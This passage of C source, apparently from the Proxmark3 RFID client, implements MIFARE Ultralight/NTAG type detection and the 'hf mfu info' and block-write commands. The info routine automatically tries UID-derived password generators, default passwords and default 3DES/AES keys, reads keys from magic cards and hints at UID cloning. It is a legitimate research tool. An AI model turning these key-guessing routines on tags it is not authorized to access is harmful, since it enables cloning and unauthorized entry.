                else if (memcmp(version, "\x00\x05\x34\x02\x01\x00\x11", 7) == 0) { tagtype = MFU_TT_NTAG_215; break; }  // Shanghai Feiju  Microelectronics Co. Ltd. China
                else if (memcmp(version, "\x00\x04\x04\x02\x01\x00\x13", 7) == 0) { tagtype = MFU_TT_NTAG_216; break; }
                else if (memcmp(version, "\x00\x04\x04\x04\x01\x00\x0F", 7) == 0) { tagtype = MFU_TT_NTAG_213_F; break; }
                else if (memcmp(version, "\x00\x04\x04\x04\x01\x00\x13", 7) == 0) { tagtype = MFU_TT_NTAG_216_F; break; }
                else if (memcmp(version, "\x00\x04\x04\x02\x03\x00\x0F", 7) == 0) { tagtype = MFU_TT_NTAG_213_TT; break; }
                else if (memcmp(version, "\x00\x04\x04\x02\x04\x00\x0F", 7) == 0) { tagtype = MFU_TT_NTAG_223_DNA; break; }
                else if (memcmp(version, "\x00\x04\x04\x08\x04\x00\x0F", 7) == 0) { tagtype = MFU_TT_NTAG_223_DNA_SD; break; }
                else if (memcmp(version, "\x00\x04\x04\x02\x05\x00\x10", 7) == 0) { tagtype = MFU_TT_NTAG_224_DNA; break; }
                else if (memcmp(version, "\x00\x04\x04\x08\x05\x00\x10", 7) == 0) { tagtype = MFU_TT_NTAG_224_DNA_SD; break; }
                else if (memcmp(version, "\x00\x04\x04\x05\x02\x01\x13", 7) == 0) { tagtype = MFU_TT_NTAG_I2C_1K; break; }
                else if (memcmp(version, "\x00\x04\x04\x05\x02\x01\x15", 7) == 0) { tagtype = MFU_TT_NTAG_I2C_2K; break; }
                else if (memcmp(version, "\x00\x04\x04\x05\x02\x02\x13", 7) == 0) { tagtype = MFU_TT_NTAG_I2C_1K_PLUS; break; }
                else if (memcmp(version, "\x00\x04\x04\x05\x02\x02\x15", 7) == 0) { tagtype = MFU_TT_NTAG_I2C_2K_PLUS; break; }
                else if (version[2] == 0x04) { tagtype = MFU_TT_NTAG; break; }
                else if (version[2] == 0x03) { tagtype = MFU_TT_UL_EV1; }
                break;
            }
            case 0x01:
                tagtype = MFU_TT_UL_C;
                break;
            case 0x00:
                tagtype = MFU_TT_UL;
                break;
            case PM3_ETIMEOUT:
            case PM3_EWRONGANSWER:
                tagtype = (MFU_TT_UL | MFU_TT_UL_C | MFU_TT_NTAG_203);
                break;  // could be UL | UL_C magic tags
            default  :
                tagtype = MFU_TT_UNKNOWN;
                break;
        }

        // This is a test from cards that doesn't answer to GET_VERSION command
        // UL vs UL-C vs NTAG203 vs FUDAN FM11NT021 (which is NTAG213 compatiable)
        if (tagtype & (MFU_TT_UL | MFU_TT_UL_C | MFU_TT_NTAG_203)) {
            if (ul_select(&card) == false) {
                return MFU_TT_UL_ERROR;
            }

            // do UL_C check first...
            uint8_t nonce[11] = {0x00};
            int status = ulc_requestAuthentication(nonce, sizeof(nonce));
            DropField();
            if (status > 1) {
                tagtype = MFU_TT_UL_C;
            } else {
                // need to re-select after authentication error
                if (ul_select(&card) == false) {
                    return MFU_TT_UL_ERROR;
                }

                uint8_t data[16] = {0x00};

                // read page 0x26-0x29 (last valid ntag203 page)
                // if error response, its ULTRALIGHT since doesn't have that memory block
                status = ul_read(0x26, data, sizeof(data), false);
                if (status <= 1) {
                    tagtype = MFU_TT_UL;
                } else {

                    // read page 44 / 0x2C
                    // if error response, its NTAG203 since doesn't have that memory block
                    status = ul_read(0x2C, data, sizeof(data), false);
                    if (status <= 1) {
                        tagtype = MFU_TT_NTAG_203;
                    } else {

                        // read page 48 / 0x30
                        // if response, its FUDAN FM11NT021
                        status = ul_read(0x30, data, sizeof(data), false);
                        if (status == sizeof(data)) {
                            tagtype = MFU_TT_NTAG_213;
                        } else  {
                            tagtype = MFU_TT_UNKNOWN;
                        }
                    }
                }
                DropField();
            }
        }

        if (tagtype & MFU_TT_UL) {
            tagtype = ul_fudan_check();
            DropField();
        }
    }

    // block 0xF0 is real memory on FM11NT082C, the NTAG21x magic test would hit it
    if (tagtype == MFU_TT_FM11NT082C) {
        return tagtype;
    }

    tagtype |= ul_magic_test();
    if (tagtype == (MFU_TT_UNKNOWN | MFU_TT_MAGIC)) {
        tagtype = (MFU_TT_UL_MAGIC);
    }

    return tagtype;
}

uint64_t GetHF14AMfU_Type(void) {
    uint8_t version[8] = {0};
    return mfu_get_type(version, 1);
}

//
//  extended tag information
//
static int CmdHF14AMfUInfo(const char *Cmd) {

    CLIParserContext *ctx;
    CLIParserInit(&ctx, "hf mfu info",
                  "Get info about MIFARE Ultralight Family styled tag.\n"
                  "Sometimes the tags are locked down, and you may need a key to be able to read the information",
                  "hf mfu info\n"
                  "hf mfu info -k AABBCCDD\n"
                  "hf mfu info --key 00112233445566778899AABBCCDDEEFF"
                 );

    void *argtable[] = {
        arg_param_begin,
        arg_str0("k", "key", "<hex>", "Authentication key ( UL-C 16 bytes, EV1/NTAG 4 bytes )"),
        arg_lit0("l", NULL, "Swap entered key's endianness"),
        arg_lit0(NULL, "force", "override `hw dbg` settings"),
        arg_lit0(NULL, "schann", "use secure channel. Must have key"),
//        arg_lit0("v", "verbose", "verbose output"),
        arg_param_end
    };
    CLIExecWithReturn(ctx, Cmd, argtable, true);

    int ak_len = 0;
    uint8_t authenticationkey[16] = {0x00};
    CLIGetHexWithReturn(ctx, 1, authenticationkey, &ak_len);
    bool swap_endian = arg_get_lit(ctx, 2);
    bool override = (arg_get_lit(ctx, 3) == false);
    bool use_schann = arg_get_lit(ctx, 4);
//    bool verbose = arg_get_lit(ctx, 5);
    CLIParserFree(ctx);

    if (ak_len) {
        if (ak_len != 16 && ak_len != 4) {
            PrintAndLogEx(WARNING, "ERROR: Key is incorrect length\n");
            return PM3_EINVARG;
        }
    }

    bool has_auth_key = false;
    if (ak_len > 0) {
        has_auth_key = true;
    }

    if (use_schann && has_auth_key == false) {
        PrintAndLogEx(WARNING, "Secure channel must be called with key");
        return PM3_EINVARG;
    }

    bool pwd_test = false;
    uint8_t data[16] = {0x00};
    bool fm11_default_key = false;
    iso14a_card_select_t card;
    int status;
    uint8_t *auth_key_ptr = authenticationkey;
    uint8_t pwd[4] = {0, 0, 0, 0};
    uint8_t *key = pwd;
    uint8_t pack[4] = {0, 0, 0, 0};
    int len;

    uint64_t tagtype = GetHF14AMfU_Type();
    if (tagtype == MFU_TT_UL_ERROR) {
        return PM3_ESOFT;
    }

    PrintAndLogEx(NORMAL, "");
    PrintAndLogEx(INFO, "--- " _CYAN_("Tag Information") " --------------------------");
    ul_print_type(tagtype, 6);

    // Swap endianness
    if (swap_endian) {
        if (ak_len == 16) {
            if (((tagtype & MFU_TT_UL_C) == MFU_TT_UL_C)) {
                auth_key_ptr = SwapEndian64(authenticationkey, ak_len, 8);
            } else if (((tagtype & MFU_TT_UL_AES) == MFU_TT_UL_AES)) {
                auth_key_ptr = SwapEndian64(authenticationkey, ak_len, 16);
            }
        } else if (ak_len == 4) {
            auth_key_ptr = SwapEndian64(authenticationkey, ak_len, 4);
        }
    }

    if (ul_auth_select(&card, tagtype, has_auth_key, auth_key_ptr, pack, sizeof(pack), use_schann) == PM3_ESOFT) {
        return PM3_ESOFT;
    }

    bool locked = false;
    // read pages 0,1,2,3 (should read 4 pages)
    status = ul_read(0, data, sizeof(data), use_schann);
    if (status <= 0) {
        DropField();
        PrintAndLogEx(ERR, "Error: tag didn't answer to READ");
        return PM3_ESOFT;
    } else if (status == 16) {
        ul_print_default(data, card.uid);
        ndef_print_CC(data + 12);
    } else {
        locked = true;
    }

    // NXP specific
    if ((tagtype & (MFU_TT_UL | MFU_TT_UL_C | MFU_TT_UL_EV1_48 | MFU_TT_UL_EV1_128 | MFU_TT_UL_EV1 | MFU_TT_UL_NANO_40 |
                    MFU_TT_NTAG | MFU_TT_NTAG_203 | MFU_TT_NTAG_210 | MFU_TT_NTAG_210u | MFU_TT_NTAG_212 |
                    MFU_TT_NTAG_213 | MFU_TT_NTAG_213_F | MFU_TT_NTAG_213_C |
                    MFU_TT_NTAG_213_TT | MFU_TT_NTAG_215 | MFU_TT_NTAG_216 | MFU_TT_NTAG_216_F |
                    MFU_TT_NTAG_223_DNA | MFU_TT_NTAG_223_DNA_SD | MFU_TT_NTAG_224_DNA | MFU_TT_NTAG_224_DNA_SD |
                    MFU_TT_NTAG_I2C_1K | MFU_TT_NTAG_I2C_2K | MFU_TT_NTAG_I2C_1K_PLUS | MFU_TT_NTAG_I2C_2K_PLUS |
                    MFU_TT_UL_AES)) &&
            ((tagtype & (MFU_TT_MAGIC | MFU_TT_MAGIC_1A | MFU_TT_MAGIC_1B | MFU_TT_MAGIC_NTAG |
                         MFU_TT_MAGIC_2 | MFU_TT_MAGIC_4 | MFU_TT_MAGIC_4_GDM | MFU_TT_MAGIC_NTAG21X)) == 0)) {
        // print silicon info
        ul_print_nxp_silicon_info(card.uid);
    }

    // UL_C Specific
    if ((tagtype & MFU_TT_UL_C)) {

        // read pages 0x28, 0x29, 0x2A, 0x2B
        uint8_t ulc_conf[16] = {0x00};
        ulc_cfg_vuln_t ulc_vuln = ULC_CFG_UNKNOWN;
        status = ul_read(0x28, ulc_conf, sizeof(ulc_conf), false);
        if (status <= 0) {
            PrintAndLogEx(ERR, "Error: tag didn't answer to page 40 read command");
            PrintAndLogEx(HINT, "Hint: Try `" _YELLOW_("hf mfu dump") "`");
            DropField();
            return PM3_ESOFT;
        }

        if (status == 16) {
            ulc_vuln = ulc_print_configuration(ulc_conf);
        } else {
            ulc_vuln = ULC_CFG_READ_PROTECTED;
            locked = true;
        }

        mfu_fingerprint(tagtype, has_auth_key, auth_key_ptr, ak_len, use_schann);
        ulc_print_config_verdict(ulc_vuln);

        DropField();

        if ((tagtype & MFU_TT_MAGIC) == MFU_TT_MAGIC) {
            //just read key
            uint8_t ulc_deskey[16] = {0x00};
            if (ul_select(&card) == false) {
                DropField();
                PrintAndLogEx(ERR, "Unable to select tag");
                return PM3_ESOFT;
            }
            status = ul_read(0x2C, ulc_deskey, sizeof(ulc_deskey), false);
            DropField();
            if (status <= 0) {
                PrintAndLogEx(ERR, "Error: tag didn't answer to READ magic");
                return PM3_ESOFT;
            }

            if (status == 16) {
                PrintAndLogEx(SUCCESS, "Reading 3des key from magic card: ");
                ulc_print_3deskey(ulc_deskey);
            }

            ulc_print_vuln_hint(ulc_vuln);
            PrintAndLogEx(NORMAL, "");
            return PM3_SUCCESS;

        } else {
            // if we called info with key, just return
            if (has_auth_key) {
                ulc_print_vuln_hint(ulc_vuln);
                PrintAndLogEx(NORMAL, "");
                return PM3_SUCCESS;
            }

            // also try to diversify default keys..  look into CmdHF14AMfGenDiverseKeys
            if (try_default_3des_keys(override, &key, false) == PM3_SUCCESS) {
                PrintAndLogEx(SUCCESS, "Found default 3des key: ");
                uint8_t keySwap[16];
                memcpy(keySwap, SwapEndian64(key, 16, 8), 16);
                ulc_print_3deskey(keySwap);
            } else {
                PrintAndLogEx(INFO, "n/a");
            }

            ulc_print_vuln_hint(ulc_vuln);
            PrintAndLogEx(NORMAL, "");
            return PM3_SUCCESS;
        }
    }

    // do counters and signature first (don't need auth)

    // ul counters are different than ntag counters
    if ((tagtype & (MFU_TT_UL_EV1_48 | MFU_TT_UL_EV1_128 | MFU_TT_UL_EV1 | MFU_TT_UL_AES))) {
        if (ulev1_print_counters(tagtype, use_schann) != 3) {
            // failed - re-select
            if (ul_auth_select(&card, tagtype, has_auth_key, auth_key_ptr, pack, sizeof(pack), use_schann) == PM3_ESOFT) {
                return PM3_ESOFT;
            }
        }
    }

    // NTAG counters?
    if ((tagtype & (MFU_TT_NTAG_213 | MFU_TT_NTAG_213_F | MFU_TT_NTAG_213_C | MFU_TT_NTAG_213_TT | MFU_TT_NTAG_215 | MFU_TT_NTAG_216))) {
        if (ntag_print_counter()) {
            // failed - re-select
            if (ul_auth_select(&card, tagtype, has_auth_key, auth_key_ptr, pack, sizeof(pack), false) == PM3_ESOFT) {
                return PM3_ESOFT;
            }
        }
    }

    // ST25TN info & signature
    if (tagtype & (MFU_TT_ST25TN512 | MFU_TT_ST25TN01K)) {
        status = ul_read(0x02, data, sizeof(data), false);
        if (status <= 1) {
            PrintAndLogEx(ERR, "Error: tag didn't answer to READ SYSBLOCK");
            DropField();
            return PM3_ESOFT;
        }
        status = ul_read(data[1] + 1, data, sizeof(data), false);
        if (status <= 1) {
            PrintAndLogEx(ERR, "Error: tag didn't answer to READ SYSBLOCK");
            DropField();
            return PM3_ESOFT;
        }
        PrintAndLogEx(INFO, "--- " _CYAN_("Tag System Information"));
        PrintAndLogEx(INFO, "              Key ID: %02x", data[3]);
        PrintAndLogEx(INFO, "     Product Version: %02x", data[2]);
        PrintAndLogEx(INFO, "        Product Code: %02x%02x", data[1], data[0]);
        uint8_t signature[32] = {0};
        for (int blkoff = 0; blkoff < 8; blkoff++) {
            status = ul_read(0x34 + blkoff, signature + (blkoff * 4), 4, false);
            if (status <= 1) {
                PrintAndLogEx(ERR, "Error: tag didn't answer to READ SYSBLOCK");
                DropField();
                return PM3_ESOFT;
            }
        }
        // check signature
        int index = originality_check_verify_ex(card.uid, 7, signature, sizeof(signature), PK_ST25TN, false, true);
        originality_check_print(signature, sizeof(signature), index);
    }

    if (tagtype & MFU_TT_FM11NT082C) {
        if (fm11nt082c_print_configuration() != PM3_SUCCESS) {
            DropField();
            return PM3_ESOFT;
        }

        PrintAndLogEx(NORMAL, "");
        PrintAndLogEx(SUCCESS, "--- " _CYAN_("Known FM11NT082C keys"));

        uint8_t zero_key[PRINTCIPHER48_KEY_SIZE] = {0};
        if ((fm11nt082c_act_auth(zero_key, &fm11_default_key) == PM3_SUCCESS) && fm11_default_key) {
            PrintAndLogEx(SUCCESS, "Key... " _GREEN_("%s"), sprint_hex_inrow(zero_key, sizeof(zero_key)));
        } else {
            PrintAndLogEx(INFO, "n/a");
        }
    }

    // Read signature
    if ((tagtype & (MFU_TT_UL_EV1_48 | MFU_TT_UL_EV1_128 | MFU_TT_UL_EV1 | MFU_TT_UL_NANO_40 |
                    MFU_TT_NTAG_210u | MFU_TT_NTAG_213 | MFU_TT_NTAG_213_F | MFU_TT_NTAG_213_C |
                    MFU_TT_NTAG_213_TT | MFU_TT_NTAG_215 | MFU_TT_NTAG_216 | MFU_TT_NTAG_216_F |
                    MFU_TT_NTAG_223_DNA | MFU_TT_NTAG_223_DNA_SD | MFU_TT_NTAG_224_DNA | MFU_TT_NTAG_224_DNA_SD |
                    MFU_TT_NTAG_I2C_1K | MFU_TT_NTAG_I2C_2K | MFU_TT_NTAG_I2C_1K_PLUS | MFU_TT_NTAG_I2C_2K_PLUS |
                    MFU_TT_UL_AES))) {

        uint8_t ulev1_signature[48] = {0x00};
        status = ulev1_readSignature(ulev1_signature, sizeof(ulev1_signature), use_schann);
        if (status < 0) {
            PrintAndLogEx(ERR, "Error: tag didn't answer to READ SIGNATURE");
            DropField();
            return PM3_ESOFT;
        }
        if (status == 32 || status == 34) {
            ulev1_print_signature(tagtype, card.uid, ulev1_signature, 32);
        } else if (status == 48) {
            ulev1_print_signature(tagtype, card.uid, ulev1_signature, 48);
        } else {
            // re-select
            if (ul_auth_select(&card, tagtype, has_auth_key, auth_key_ptr, pack, sizeof(pack), use_schann) == PM3_ESOFT) {
                return PM3_ESOFT;
            }
        }

        // Get Version
        uint8_t version[10] = {0x00};
        status = ulev1_getVersion(version, sizeof(version), use_schann);
        if (status < 0) {
            PrintAndLogEx(ERR, "Error: tag didn't answer to GETVERSION");
            DropField();
            return PM3_ESOFT;
        } else if (status == 10) {
            ulev1_print_version(version);
        } else {
            locked = true;
            if (ul_auth_select(&card, tagtype, has_auth_key, auth_key_ptr, pack, sizeof(pack), use_schann) == PM3_ESOFT) {
                return PM3_ESOFT;
            }
        }

        uint8_t startconfigblock = 0;
        uint8_t ulev1_conf[16] = {0x00};

        // UL-AES config doesn't sit in the last four pages,  those are the AES keys.
        // Its config pages are read further down
        if ((tagtype & MFU_TT_UL_AES) != MFU_TT_UL_AES) {
            startconfigblock = mfu_get_config_page(tagtype, version);
        }

        if (startconfigblock) { // if we know where the config block is...
            status = ul_read(startconfigblock, ulev1_conf, sizeof(ulev1_conf), use_schann);
            if (status <= 0) {
                PrintAndLogEx(ERR, "Error: tag didn't answer to READ EV1");
                DropField();
                return PM3_ESOFT;
            } else if (status == 16) {
                // save AUTHENTICATION LIMITS for later:
                pwd_test = mfu_pwd_test_ok(tagtype, ulev1_conf);
                // add pwd / pack if used from cli
                if (has_auth_key) {
                    memcpy(ulev1_conf + 8, auth_key_ptr, 4);
                    memcpy(ulev1_conf + 12, pack, 2);
                }
                if (tagtype & (MFU_NTAG_I2C_PLUS | MFU_NTAG_223 | MFU_NTAG_224)) {
                    ntag_print_configuration(tagtype, ulev1_conf, startconfigblock);
                } else {
                    ulev1_print_configuration(tagtype, ulev1_conf, startconfigblock);
                }
            }
        }

        // Only check extended config and skip passwords for Ul AES
        if ((tagtype & MFU_TT_UL_AES) == MFU_TT_UL_AES) {
            // read pages 0x28, (lock bytes) - we are skipping this block
            // read pages 0x29, 0x2A, 0x2B, 0x2C  (cfg1, cfg2, RFU, RFU)
            uint8_t ulaes_conf[16] = {0x00};
            status = ul_read(0x29, ulaes_conf, sizeof(ulaes_conf), use_schann);
            if (status == 16) {
                ulaes_print_configuration(ulaes_conf, 0x29);

                memset(ulaes_conf, 0, sizeof(ulaes_conf));
                // read page 0x2D, (CMAC CFG)
                status = ul_read(0x2D, ulaes_conf, sizeof(ulaes_conf), use_schann);
                if (status == 16) {
                    ulaes_print_configuration(ulaes_conf, 0x2D);
                } else {
                    PrintAndLogEx(WARNING, "Warning: block 0x2D cannot be read");
                    locked = true;
                }
            } else {
                PrintAndLogEx(WARNING, "Warning: block 0x29 cannot be read");
                locked = true;
            }

            DropField();

            if (ak_len != 16) {
                // also try to diversify default keys..  look into CmdHF14AMfGenDiverseKeys
                if (try_default_aes_keys(override, use_schann, false) != PM3_SUCCESS) {
                    PrintAndLogEx(INFO, "n/a");
                }
                DropField();
            }

            if (ul_auth_select(&card, tagtype, has_auth_key, auth_key_ptr, pack, sizeof(pack), use_schann) == PM3_ESOFT) {
                return PM3_ESOFT;
            }
            goto out;
        }


        // AUTHLIMIT, (number of failed authentications)
        // 0 = limitless.
        // 1-7 = limit. No automatic tries then.
        // hasAuthKey,  if we was called with key, skip test.
        if (pwd_test && (has_auth_key == false)) {
            PrintAndLogEx(NORMAL, "");
            PrintAndLogEx(SUCCESS, "--- " _CYAN_("Known EV1/NTAG passwords"));

            // test pwd gen A
            num_to_bytes(ul_ev1_pwdgenA(card.uid), 4, key);
            len = ulev1_requestAuthentication(key, pack, sizeof(pack));
            if (len > -1) {
                has_auth_key = true;
                ak_len = 4;
                memcpy(authenticationkey, key, 4);
                PrintAndLogEx(SUCCESS, "Password... " _GREEN_("%s") "  pack... " _GREEN_("%02X%02X"), sprint_hex_inrow(key, 4), pack[0], pack[1]);
                goto out;
            }

            if (ul_auth_select(&card, tagtype, has_auth_key, auth_key_ptr, pack, sizeof(pack), use_schann) == PM3_ESOFT) {
                return PM3_ESOFT;
            }

            // test pwd gen B
            num_to_bytes(ul_ev1_pwdgenB(card.uid), 4, key);
            len = ulev1_requestAuthentication(key, pack, sizeof(pack));
            if (len > -1) {
                has_auth_key = true;
                ak_len = 4;
                memcpy(authenticationkey, key, 4);
                PrintAndLogEx(SUCCESS, "Password... " _GREEN_("%s") "  pack... " _GREEN_("%02X%02X"), sprint_hex_inrow(key, 4), pack[0], pack[1]);
                goto out;
            }

            if (ul_auth_select(&card, tagtype, has_auth_key, auth_key_ptr, pack, sizeof(pack), use_schann) == PM3_ESOFT) {
                return PM3_ESOFT;
            }

            // test pwd gen C
            num_to_bytes(ul_ev1_pwdgenC(card.uid), 4, key);
            len = ulev1_requestAuthentication(key, pack, sizeof(pack));
            if (len > -1) {
                has_auth_key = true;
                ak_len = 4;
                memcpy(authenticationkey, key, 4);
                PrintAndLogEx(SUCCESS, "Password... " _GREEN_("%s") "  pack... " _GREEN_("%02X%02X"), sprint_hex_inrow(key, 4), pack[0], pack[1]);
                goto out;
            }

            if (ul_auth_select(&card, tagtype, has_auth_key, auth_key_ptr, pack, sizeof(pack), use_schann) == PM3_ESOFT) {
                return PM3_ESOFT;
            }

            // test pwd gen D
            num_to_bytes(ul_ev1_pwdgenD(card.uid), 4, key);
            len = ulev1_requestAuthentication(key, pack, sizeof(pack));
            if (len > -1) {
                has_auth_key = true;
                ak_len = 4;
                memcpy(authenticationkey, key, 4);
                PrintAndLogEx(SUCCESS, "Password... " _GREEN_("%s") "  pack... " _GREEN_("%02X%02X"), sprint_hex_inrow(key, 4), pack[0], pack[1]);
                goto out;
            }

            if (ul_auth_select(&card, tagtype, has_auth_key, auth_key_ptr, pack, sizeof(pack), use_schann) == PM3_ESOFT) {
                return PM3_ESOFT;
            }

            for (uint8_t i = 0; i < ARRAYLEN(default_pwd_pack); ++i) {
                key = default_pwd_pack[i];
                len = ulev1_requestAuthentication(key, pack, sizeof(pack));
                if (len > -1) {
                    has_auth_key = true;
                    ak_len = 4;
                    memcpy(authenticationkey, key, 4);
                    PrintAndLogEx(SUCCESS, "Password... " _GREEN_("%s") "  pack... " _GREEN_("%02X%02X"), sprint_hex_inrow(key, 4), pack[0], pack[1]);
                    break;
                } else {
                    if (ul_auth_select(&card, tagtype, has_auth_key, auth_key_ptr, pack, sizeof(pack), false) == PM3_ESOFT) {
                        return PM3_ESOFT;
                    }
                }
            }
            if (len < 1) {
                PrintAndLogEx(WARNING, _YELLOW_("password not known"));
                PrintAndLogEx(HINT, "Hint: Try `" _YELLOW_("hf mfu pwdgen") "` for suggestions");
            }
        } else {
            if (locked) {
                PrintAndLogEx(HINT, "Hint: Try `" _YELLOW_("hf mfu pwdgen") "` for suggestions");
            }
        }
    } else if (tagtype & MFU_TT_NTAG) {
        // memory layout not known, only print the version
        uint8_t version[10] = {0x00};
        if (ulev1_getVersion(version, sizeof(version), use_schann) == 10) {
            ulev1_print_version(version);
        }
    }

out:
    DropField();

    mfu_fingerprint(tagtype, has_auth_key, auth_key_ptr, ak_len, use_schann);

    if (locked) {
        PrintAndLogEx(INFO, "\nTag appears to be locked, try using a key to get more info");
        PrintAndLogEx(HINT, "Hint: Try `" _YELLOW_("hf mfu pwdgen") "` for suggestions");
    }

    if (tagtype & (MFU_TT_MAGIC_1A | MFU_TT_MAGIC_1B | MFU_TT_MAGIC_2)) {
        PrintAndLogEx(HINT, "Hint: Try `" _YELLOW_("script run hf_mfu_setuid -h") "` to set UID");
    }

    if (fm11_default_key) {
        PrintAndLogEx(HINT, "Hint: Try `" _YELLOW_("hf mfu fmauth") "` to authenticate with the default key");
    }

    PrintAndLogEx(NORMAL, "");
    return PM3_SUCCESS;
}

//
//  Write Single Block
//
static int CmdHF14AMfUWrBl(const char *Cmd) {

    CLIParserContext *ctx;
    CLIParserInit(&ctx, "hf mfu wrbl",
                  "Write a block. It autodetects card type.",
                  "hf mfu wrbl -b 0 -d 01234567\n"
                  "hf mfu wrbl -b 0 -d 01234567 -k AABBCCDD\n"
                  "hf mfu wrbl -b 0 -d 01234567 -k 00112233445566778899AABBCCDDEEFF\n"
                  "hf mfu wrbl -b 0 -d 01234567 -k 00112233445566778899AABBCCDDEEFF --schann"
                 );

    void *argtable[] = {
        arg_param_begin,
        arg_str0("k", "key", "<hex>", "Authentication key ( UL-C/UL-AES 16 bytes, EV1/NTAG 4 bytes )"),
        arg_lit0("l", NULL, "Swap entered key's endianness"),
        arg_int1("b", "block", "<dec>", "Block number to write"),
        arg_str1("d", "data", "<hex>", "Block data ( 4 or 16 hex bytes, 16 hex bytes will do a compatibility write )"),
        arg_lit0(NULL, "force", "Force operation even if address is out of range"),
        arg_lit0(NULL, "schann", "use secure channel. Must have key"),
        arg_param_end
    };
    CLIExecWithReturn(ctx, Cmd, argtable, false);

    int ak_len = 0;
    uint8_t authenticationkey[16] = {0x00};
    CLIGetHexWithReturn(ctx, 1, authenticationkey, &ak_len);
    bool swap_endian = arg_get_lit(ctx, 2);

    int blockno = arg_get_int_def(ctx, 3, -1);

    int datalen = 0;
    uint8_t data[16] = {0x00};
    CLIGetHexWithReturn(ctx, 4, data, &datalen);

    bool force = arg_get_lit(ctx, 5);
    bool use_schann = arg_get_lit(ctx, 6);
    CLIParserFree(ctx);

    bool has_auth_key = false;
    bool has_pwd = false;
    if (ak_len == 16) {
        has_auth_key = true;
    } else if (ak_len == 4) {
        has_pwd = true;
    } else if (ak_len != 0) {
        PrintAndLogEx(WARNING, "ERROR: Key is incorrect length\n");
        return PM3_EINVARG;
    }

    if (use_schann && has_auth_key == false) {
        PrintAndLogEx(WARNING, "Secure channel must be called with key");
        return PM3_EINVARG;
    }

    if (blockno < 0) {
        PrintAndLogEx(WARNING, "Wrong block number");
        return PM3_EINVARG;
    }

    if (datalen != 16 && datalen != 4) {
        PrintAndLogEx(WARNING, "Wrong data length. Expect 16 or 4, got %d", datalen);
        return PM3_EINVARG;
    }

    uint8_t *auth_key_ptr = authenticationkey;

    // starting with getting tagtype
    uint64_t tagtype = GetHF14AMfU_Type();
    if (tagtype == MFU_TT_UL_ERROR) {
        return PM3_ESOFT;
    }

    uint8_t maxblockno = 0;
    for (uint8_t idx = 1; idx < ARRAYLEN(UL_TYPES_ARRAY); idx++) {
        if ((tagtype & UL_TYPES_ARRAY[idx]) == UL_TYPES_ARRAY[idx]) {
            maxblockno = UL_MEMORY_ARRAY[idx];
            break;
        }
    }
    if ((blockno > maxblockno) && (!force)) {
        PrintAndLogEx(WARNING, "block number too large. Max block is %u/0x%02X \n", maxblockno, maxblockno);
        return PM3_EINVARG;
    }

    // ONLY UL-C supports Compability Write,  not UL-AES
    if ((datalen == 16) && ((tagtype & MFU_TT_UL_AES) == MFU_TT_UL_AES)) {
        PrintAndLogEx(WARNING, "UL-AES doesn't support 16 byte compability writes");
        return PM3_EINVARG;
    }

    // Swap endianness
    if (swap_endian) {
        if (ak_len == 16) {
            if (((tagtype & MFU_TT_UL_C) == MFU_TT_UL_C)) {
                auth_key_ptr = SwapEndian64(authenticationkey, ak_len, 8);
            } else if (((tagtype & MFU_TT_UL_AES) == MFU_TT_UL_AES)) {
                auth_key_ptr = SwapEndian64(authenticationkey, ak_len, 16);
            }
        } else if (ak_len == 4) {
            auth_key_ptr = SwapEndian64(authenticationkey, ak_len, 4);
        }
    }

    if (blockno <= 3)
        PrintAndLogEx(INFO, "Special block: %0d ( 0x%02X ) [ %s]", blockno, blockno, sprint_hex(data, datalen));
    else
        PrintAndLogEx(INFO, "Block: %0d ( 0x%02X ) [ %s]", blockno, blockno, sprint_hex(data, datalen));

    if (has_auth_key) {
        if (((tagtype & MFU_TT_UL_C) == MFU_TT_UL_C)) {
            PrintAndLogEx(INFO, "Using %s... " _GREEN_("%s"), "3des", sprint_hex_inrow(authenticationkey, ak_len));
        } else if (((tagtype & MFU_TT_UL_AES) == MFU_TT_UL_AES)) {
            PrintAndLogEx(INFO, "Using %s... " _GREEN_("%s"), "aes", sprint_hex_inrow(authenticationkey, ak_len));
        }
    } else if (has_pwd) {
        PrintAndLogEx(INFO, "Using %s... " _GREEN_("%s"), "pwd", sprint_hex_inrow(authenticationkey, ak_len));
    }

    uint8_t keytype = 0;
    if (has_auth_key || has_pwd) {
        if ((tagtype & MFU_TT_UL_C) == MFU_TT_UL_C) {
            keytype = 1; // UL_C auth
        } else if ((tagtype & MFU_TT_UL_AES) == MFU_TT_UL_AES) {
            keytype = 3; // UL_AES auth
        } else {
            keytype = 2; // UL_EV1/NTAG auth
        }
    }

    // Send write Block.
    uint8_t *d = data;
    int res = 0;
    if (datalen == 16) {
        // Comp write may take 16bytes, but only write 4bytes.   See UL-C datasheet
        for (uint8_t i = 0; i < 4; i++) {

            res = mfu_write_block(d, 4, keytype, auth_key_ptr, blockno + i, use_schann);
            if (res == PM3_SUCCESS) {
                d += 4;
            } else {
                PrintAndLogEx(INFO, "Write ( %s )", _RED_("fail"));
                return PM3_ESOFT;
            }
        }

        if (res == PM3_SUCCESS) {
            PrintAndLogEx(SUCCESS, "Write ( " _GREEN_("ok") " )");
            PrintAndLogEx(HINT, "Hint: Try `" _YELLOW_("hf mfu rdbl -b %u") "` to verify ", blockno);
        }

    } else {
        res = mfu_write_block(data, datalen, keytype, auth_key_ptr, blockno, use_schann);
        switch (res) {
            case PM3_SUCCESS: {
                PrintAndLogEx(SUCCESS, "Write ( " _GREEN_("ok") " )");
                PrintAndLogEx(HINT, "Hint: Try `" _YELLOW_("hf mfu rdbl -b %u") "` to verify ", blockno);
                break;
            }
            case PM3_ESOFT: {
                PrintAndLogEx(FAILED, "Write ( " _RED_("fail") " )");
                PrintAndLogEx(HINT, "Hint: Check password / key!");
                break;
            }
            case PM3_ECARDEXCHANGE: {
                PrintAndLogEx(FAILED, "Write ( " _RED_("fail") " )");
                PrintAndLogEx(HINT, "Hint: Block may be locked, or need a password / key");
                break;
            }
            case PM3_ETIMEOUT: {
                PrintAndLogEx(WARNING, "command execution time out");
                break;
            }
            default: {
                PrintAndLogEx(FAILED, "Write ( " _RED_("fail") " )");
                break;
            }
        }
    }

    return res;
}
//
//  Read Single Block
//
static int CmdHF14AMfURdBl(const char *Cmd) {

    CLIParserContext *ctx;
    CLIParserInit(&ctx, "hf mfu rdbl",
                  "Read a block and print. It autodetects card type.",
                  "hf mfu rdbl -b 0\n"
                  "hf mfu rdbl -b 0 -k AABBCCDD\n"
                  "hf mfu rdbl -b 0 --key 00112233445566778899AABBCCDDEEFF\n"
                  "hf mfu rdbl -b 0 --key 00112233445566778899AABBCCDDEEFF --schann"
                 );

    void *argtable[] = {
        arg_param_begin,
